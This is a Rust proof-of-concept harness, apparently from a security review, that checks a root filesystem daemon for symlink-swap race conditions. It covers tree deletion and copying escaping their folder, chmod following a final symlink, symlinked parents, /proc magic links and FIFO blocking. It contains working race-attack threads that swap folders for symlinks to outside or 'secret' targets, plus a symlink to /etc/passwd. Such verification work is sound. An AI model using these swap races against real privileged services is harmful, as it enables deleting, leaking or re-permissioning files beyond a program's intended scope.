//! Q2 — R2 re-check against the real daemon (Spawn::Direct, this user), with
//! REAL concurrent swaps (no delegating wrapper), plus the strict walk's edges.
//!
//! Q2a  remove_tree while an attacker swaps a subdirectory for a symlink to an
//!      outside folder, in a tight loop.
//! Q2b  recursive copy root -> local while an attacker swaps a source subfolder
//!      for a symlink to a "secret" folder.
//! Q2c  set_attrs (the copy's metadata step) while the attacker swaps the final
//!      name for a symlink: `chmodat(.., AtFlags::empty())` (strict.rs:481)
//!      FOLLOWS a final symlink.
//! Q2d  a symlinked PARENT for mkdir / rename / open_write / write_beneath /
//!      remove / symlink.
//! Q2e  traversal edges: legit symlink component (/sdcard style), /proc magic
//!      links, a mount point.
//! Q2f  open_read of a FIFO: the type check (strict.rs:239) runs after a
//!      blocking open.
use std::fs;
use std::io::{Read, Write};
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use fs_backend::*;
use fs_local::LocalBackend;
use fs_root::RootBackend;
use fs_types::{BPath, FileKind};
use review12_proofs::*;

fn cx_run<T>(f: impl FnOnce(&OpCtx<'_>) -> T) -> T {
    let t = CancelToken::new();
    let cx = OpCtx::new(&t);
    f(&cx)
}

fn make_files(dir: &Path, n: usize, prefix: &str) {
    fs::create_dir_all(dir).unwrap();
    for i in 0..n {
        fs::write(dir.join(format!("{prefix}-{i}")), b"x").unwrap();
    }
}

/// Swaps `victim` <-> symlink(target) as fast as possible until stopped.
fn swapper(victim: PathBuf, target: PathBuf, stop: Arc<AtomicBool>, swaps: Arc<AtomicU64>) -> std::thread::JoinHandle<()> {
    std::thread::spawn(move || {
        let aside = victim.with_extension("aside");
        while !stop.load(Ordering::Relaxed) {
            if fs::rename(&victim, &aside).is_ok() {
                let _ = symlink(&target, &victim);
                swaps.fetch_add(1, Ordering::Relaxed);
                std::thread::yield_now();
                let _ = fs::remove_file(&victim);
                let _ = fs::rename(&aside, &victim);
            } else {
                std::thread::yield_now();
            }
        }
    })
}

fn q2a(work: &Path, root: &RootBackend) {
    println!("Q2a  remove_tree vs a live symlink swapper (100 trials)");
    let mut outside_lost = 0usize;
    let mut total_swaps = 0;
    for trial in 0..100 {
        let d = fresh(work, &format!("q2a-{trial}"));
        let outside = d.join("precious");
        make_files(&outside, 50, "precious");
        let tree = d.join("deleteme");
        for sub in ["cache", "cache/deep", "other"] {
            make_files(&tree.join(sub), 100, "junk");
        }
        let stop = Arc::new(AtomicBool::new(false));
        let swaps = Arc::new(AtomicU64::new(0));
        let h1 = swapper(tree.join("cache"), outside.clone(), Arc::clone(&stop), Arc::clone(&swaps));
        let h2 = swapper(tree.join("cache/deep"), outside.clone(), Arc::clone(&stop), Arc::clone(&swaps));
        let _ = cx_run(|cx| root.remove_tree(&bp(&tree), cx, &mut |_, _| TreeErrorAction::Skip, &mut |_| {}));
        stop.store(true, Ordering::Relaxed);
        h1.join().unwrap();
        h2.join().unwrap();
        total_swaps += swaps.load(Ordering::Relaxed);
        // Count only the precious files (the attacker's own swapper may drop
        // extra symlinks into outside/ when it races through its own link).
        let left = fs::read_dir(&outside)
            .map(|r| r.flatten().filter(|e| e.file_name().to_string_lossy().starts_with("precious-")).count())
            .unwrap_or(0);
        outside_lost += 50usize.saturating_sub(left);
    }
    println!("  {total_swaps} swaps performed; files lost OUTSIDE the tree: {outside_lost}");
    println!("RESULT Q2a: {}", if outside_lost == 0 { "R2 not reproduced" } else { "CONFIRMED: root delete escaped the tree" });
}

fn q2b(work: &Path, root: &RootBackend) {
    println!("\nQ2b  recursive copy root -> local vs a symlink swapper on a source folder (50 trials)");
    let local = LocalBackend::new();
    let mut leaked = 0usize;
    for trial in 0..50 {
        let d = fresh(work, &format!("q2b-{trial}"));
        let secret = d.join("secret");
        make_files(&secret, 20, "SECRET");
        let src = d.join("src");
        make_files(&src.join("sub"), 200, "ok");
        make_files(&src.join("sub2"), 200, "ok");
        let dst = d.join("dst");
        let stop = Arc::new(AtomicBool::new(false));
        let swaps = Arc::new(AtomicU64::new(0));
        let h = swapper(src.join("sub"), secret.clone(), Arc::clone(&stop), Arc::clone(&swaps));
        let _ = cx_run(|cx| copy_node(root, &bp(&src), &local, &bp(&dst), &CopyOpts::default(), cx, &mut |_| {}));
        stop.store(true, Ordering::Relaxed);
        h.join().unwrap();
        let out = std::process::Command::new("sh")
            .arg("-c")
            .arg(format!("find '{}' -name 'SECRET-*' 2>/dev/null | wc -l", dst.display()))
            .output()
            .unwrap();
        leaked += String::from_utf8_lossy(&out.stdout).trim().parse::<usize>().unwrap_or(0);
    }
    println!("  secret files that reached the destination: {leaked}");
    println!("RESULT Q2b: {}", if leaked == 0 { "not reproduced" } else { "CONFIRMED: root copy read outside its tree" });
}

fn q2c(work: &Path, root: &RootBackend) {
    println!("\nQ2c  set_attrs(mode) vs a final-name symlink swap (the copy's metadata step on a temp in a writable folder)");
    let d = fresh(work, "q2c");
    let victim = d.join("victim-packages.xml");
    fs::write(&victim, b"precious").unwrap();
    fs::set_permissions(&victim, fs::Permissions::from_mode(0o600)).unwrap();
    let dir = d.join("dest");
    fs::create_dir(&dir).unwrap();
    let name = dir.join(".blazer-tmp-x");
    let stop = Arc::new(AtomicBool::new(false));
    let attacker = {
        let name = name.clone();
        let victim = victim.clone();
        let stop = Arc::clone(&stop);
        std::thread::spawn(move || {
            while !stop.load(Ordering::Relaxed) {
                let _ = fs::write(&name, b"tmp");
                std::thread::yield_now();
                let _ = fs::remove_file(&name);
                let _ = symlink(&victim, &name);
                std::thread::yield_now();
                let _ = fs::remove_file(&name);
            }
        })
    };
    let start = Instant::now();
    let mut calls = 0;
    let mut hit_after = None;
    while start.elapsed() < Duration::from_secs(20) {
        let attrs = SetAttrs { mode: Some(0o100644), ..Default::default() };
        let _ = cx_run(|cx| root.set_attrs(&bp(&name), &attrs, false, cx));
        calls += 1;
        let m = fs::metadata(&victim).unwrap().permissions().mode() & 0o7777;
        if m != 0o600 {
            hit_after = Some((calls, m));
            break;
        }
    }
    stop.store(true, Ordering::Relaxed);
    attacker.join().unwrap();
    match hit_after {
        Some((n, m)) => {
            println!("  after {n} set_attrs calls on {}: victim (outside, never named) mode is now {m:o}", name.display());
            println!("RESULT Q2c: CONFIRMED: chmod follows a final symlink (strict.rs:481 chmodat with AtFlags::empty())");
            fs::set_permissions(&victim, fs::Permissions::from_mode(0o600)).ok();
        }
        None => println!("RESULT Q2c: not reproduced in {calls} calls / 20 s"),
    }
}

fn q2d(work: &Path, root: &RootBackend) {
    println!("\nQ2d  a symlinked parent component for each mutating op");
    let d = fresh(work, "q2d");
    let outside = d.join("outside");
    fs::create_dir(&outside).unwrap();
    fs::write(outside.join("keep"), b"keep").unwrap();
    let t = d.join("tree");
    fs::create_dir(&t).unwrap();
    fs::write(t.join("a"), b"a").unwrap();
    symlink(&outside, t.join("link")).unwrap();
    let show = |what: &str, r: Result<(), fs_types::FsError>| println!("  {what:<44} -> {}", match r { Ok(()) => "Ok (!)".to_string(), Err(e) => format!("refused: {e}") });
    show("mkdir tree/link/new", cx_run(|cx| root.mkdir(&bp(&t.join("link/new")), None, cx)));
    show("rename tree/a -> tree/link/a", cx_run(|cx| root.rename(&bp(&t.join("a")), &bp(&t.join("link/a")), RenameFlags { no_replace: true }, cx)));
    show("open_write tree/link/f", cx_run(|cx| root.open_write(&bp(&t.join("link/f")), WriteOpts { create: Create::Exclusive, truncate: true, append: false, mode: None }, cx).map(|_| ())));
    show("remove tree/link/keep", cx_run(|cx| root.remove(&bp(&t.join("link/keep")), false, cx)));
    show("symlink tree/link/s", cx_run(|cx| root.symlink(b"/etc/passwd", &bp(&t.join("link/s")), cx)));
    show("remove_tree tree/link", cx_run(|cx| root.remove_tree(&bp(&t.join("link")), cx, &mut |_, _| TreeErrorAction::Skip, &mut |_| {})));
    let mut data: &[u8] = b"payload";
    show("write_beneath(tree, [link, f])", cx_run(|cx| root.write_beneath(&bp(&t), &[b"link".to_vec(), b"f".to_vec()], FileKind::File, None, None, false, Some(&mut data as &mut dyn Read), cx, &mut |_| {})));
    show("write_beneath(tree, [link, sub]) dir", cx_run(|cx| root.write_beneath(&bp(&t), &[b"link".to_vec(), b"sub".to_vec()], FileKind::Dir, None, None, false, None, cx, &mut |_| {})));
    let mut names: Vec<String> = fs::read_dir(&outside).unwrap().flatten().map(|e| e.file_name().to_string_lossy().into_owned()).collect();
    names.sort();
    println!("  outside/ now holds: {names:?}  (before: [\"keep\"]); tree/link is {}", if fs::symlink_metadata(t.join("link")).map(|m| m.file_type().is_symlink()).unwrap_or(false) { "still the symlink (removed the link only if missing)" } else { "GONE (the symlink itself was unlinked, target untouched)" });
}

fn q2e(work: &Path, root: &RootBackend) {
    println!("\nQ2e  traversal edges");
    let d = fresh(work, "q2e");
    let real = d.join("storage/emulated/0");
    fs::create_dir_all(&real).unwrap();
    fs::write(real.join("DCIM.jpg"), b"jpg").unwrap();
    fs::create_dir_all(d.join("storage/self")).unwrap();
    symlink(&real, d.join("storage/self/primary")).unwrap();
    symlink(d.join("storage/self/primary"), d.join("sdcard")).unwrap();
    let lst = |p: &Path| -> String {
        let mut n = 0;
        match cx_run(|cx| root.list(&bp(p), cx, &mut |_| { n += 1; std::ops::ControlFlow::Continue(()) })) {
            Ok(()) => format!("Ok, {n} entries"),
            Err(e) => format!("refused: {e}"),
        }
    };
    println!("  list <scratch>/sdcard (symlink chain like /sdcard)   -> {}", lst(&d.join("sdcard")));
    println!("  list <scratch>/sdcard/  via a symlinked COMPONENT     -> stat sdcard/DCIM.jpg: {}", match cx_run(|cx| root.stat(&bp(&d.join("sdcard/DCIM.jpg")), false, cx)) { Ok(_) => "Ok".into(), Err(e) => format!("refused: {e}") });
    println!("  list /proc/self (magic symlink)                      -> {}", lst(Path::new("/proc/self")));
    let me = std::process::id();
    println!("  list /proc/{me}/fd (real dirs, magic-link entries)  -> {}", lst(Path::new(&format!("/proc/{me}/fd"))));
    println!("  open_read /proc/{me}/root/etc/hostname (magic link in the walk) -> {}", match cx_run(|cx| root.open_read(&BPath::parse(format!("/proc/{me}/root/etc/hostname").as_bytes()).unwrap(), cx)) { Ok(_) => "Ok (!)".into(), Err(e) => format!("refused: {e}") });
    println!("  open_read /proc/{me}/cwd as the final component      -> {}", match cx_run(|cx| root.open_read(&BPath::parse(format!("/proc/{me}/cwd").as_bytes()).unwrap(), cx)) { Ok(_) => "Ok (!)".into(), Err(e) => format!("refused: {e}") });
    println!("  list /dev/shm (a mount point)                        -> {}", lst(Path::new("/dev/shm")));
    // `/etc` is a real dir on Fedora; on Android /etc, /d, /bin, /data/user/0 are symlinks.
    println!("  BPath::parse(\"/storage/../data/system\")             -> {:?}", BPath::parse(b"/storage/../data/system").map(|p| p.to_bytes()).map_err(|e| e.to_string()));
    println!("  BPath::parse(\"//storage//./emulated/\")              -> {:?}", BPath::parse(b"//storage//./emulated/").map(|p| String::from_utf8_lossy(&p.to_bytes()).into_owned()));
}

fn q2f(work: &Path, root: &RootBackend) {
    println!("\nQ2f  open_read of a FIFO (e.g. tapping it / a thumbnail / a copy of a folder that holds one)");
    let d = fresh(work, "q2f");
    let fifo = d.join("pipe");
    std::process::Command::new("mkfifo").arg(&fifo).status().unwrap();
    let r1 = root.clone();
    let p = bp(&fifo);
    let start = Instant::now();
    let first = std::thread::spawn(move || {
        let r = cx_run(|cx| r1.open_read(&p, cx).map(|_| ()));
        (start.elapsed(), r.map_err(|e| e.to_string()))
    });
    std::thread::sleep(Duration::from_millis(500));
    let r2 = root.clone();
    let dd = bp(&d);
    let s2 = Instant::now();
    let second = with_timeout(60.0, move || {
        let r = cx_run(|cx| r2.stat(&dd, false, cx).map(|_| ()));
        (s2.elapsed(), r.map_err(|e| e.to_string()))
    });
    let (t1, r1) = first.join().unwrap();
    println!("  open_read(fifo) returned after {:.1} s: {:?}", t1.as_secs_f64(), r1);
    if let Some((t2, r2)) = second {
        println!("  a second caller (stat of the folder) waited {:.1} s: {:?}", t2.as_secs_f64(), r2);
    }
    let left = procs_named("rootd");
    println!("  rootd processes alive now: {:?} (as this user the teardown's SIGKILL works; a uid-0 daemon would stay blocked in open(2))", left);
    // Unblock any reader so nothing is left behind.
    let _ = fs::OpenOptions::new().write(true).custom_flags_nonblock(&fifo);
    println!("RESULT Q2f: {}", if t1 >= Duration::from_secs(25) { "CONFIRMED: a FIFO blocks the root daemon until the 30 s deadline, and every other root call waits behind it" } else { "not reproduced" });
}

trait NonBlock {
    fn custom_flags_nonblock(&mut self, p: &Path) -> std::io::Result<fs::File>;
}
impl NonBlock for fs::OpenOptions {
    fn custom_flags_nonblock(&mut self, p: &Path) -> std::io::Result<fs::File> {
        use std::os::unix::fs::OpenOptionsExt;
        self.custom_flags(0o4000).open(p)
    }
}

fn main() {
    let work = PathBuf::from(std::env::args().nth(1).expect("work dir"));
    let only = std::env::args().nth(2).unwrap_or_default();
    let root = RootBackend::direct(sibling("rootd"));
    if only.is_empty() || only == "a" { q2a(&work, &root); }
    if only.is_empty() || only == "b" { q2b(&work, &root); }
    if only.is_empty() || only == "c" { q2c(&work, &root); }
    if only.is_empty() || only == "d" { q2d(&work, &root); }
    if only.is_empty() || only == "e" { q2e(&work, &root); }
    if only.is_empty() || only == "f" { q2f(&work, &root); }
    let _ = std::io::stdout().flush();
}
